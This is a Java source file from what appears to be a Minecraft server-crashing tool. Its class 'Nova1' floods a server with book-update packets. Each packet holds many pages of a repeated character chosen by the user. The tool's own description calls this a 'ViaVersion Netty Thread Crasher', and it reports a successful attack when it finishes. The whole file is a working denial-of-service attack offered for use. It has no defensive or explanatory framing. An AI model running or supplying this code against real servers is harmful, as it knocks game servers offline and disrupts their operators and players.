package us.whitedev.crashers.impl;

import net.minecraft.network.packet.c2s.play.BookUpdateC2SPacket;
import us.whitedev.crashers.Crasher;
import us.whitedev.helpers.PacketHelper;
import us.whitedev.utils.OptionType;
import us.whitedev.utils.OptionUtil;

import java.util.ArrayList;
import java.util.List;
import java.util.Optional;

public class Nova1 implements Crasher {
    private static final String METHOD_NAME = "Nova1";
    private boolean enabled = false;

    @Override
    public void onMethod(String[] args) {
        int packets = Integer.parseInt(args[2]);
        int pagesAmount = Integer.parseInt(args[3]);
        int size = Integer.parseInt(args[4]);
        String mode = args[5].toUpperCase();
        setEnabled(true);
        msgHelper.sendMessage("Starting crashing with &f" + getName(), true);

        for (int i = 0; i < packets; i++) {
            List<String> pages = new ArrayList<>();
            String content = switch (mode) {
                case "INDEX" -> "{";
                case "NONE" -> "x";
                default -> ".";
            };
            for (int j = 0; j <= pagesAmount; j++) pages.add(content.repeat(size));
            // BookUpdateC2SPacket(int slot, List<String> pages, Optional<String> title)
            PacketHelper.send(new BookUpdateC2SPacket(-1, pages, Optional.of("xynis")));
        }

        setEnabled(false);
        msgHelper.sendMessage("Attack &asuccessful &7finished!", true);
    }

    @Override public String getName() { return METHOD_NAME; }
    @Override public boolean getEnabled() { return enabled; }
    @Override public void setEnabled(boolean bool) { this.enabled = bool; }
    @Override public String getArgsUsage() { return "packets[100], pages[100], size[1], mode[legacy]"; }
    @Override public String getDescription() { return "ViaVersion Netty Thread Crasher"; }
    @Override public List<OptionUtil> getOptions() {
        return List.of(
            new OptionUtil("Packets", OptionType.INTEGER),
            new OptionUtil("Pages", OptionType.INTEGER),
            new OptionUtil("Size", OptionType.INTEGER),
            new OptionUtil("Mode", OptionType.LIST, new String[]{"Legacy","Index","None"})
        );
    }
}
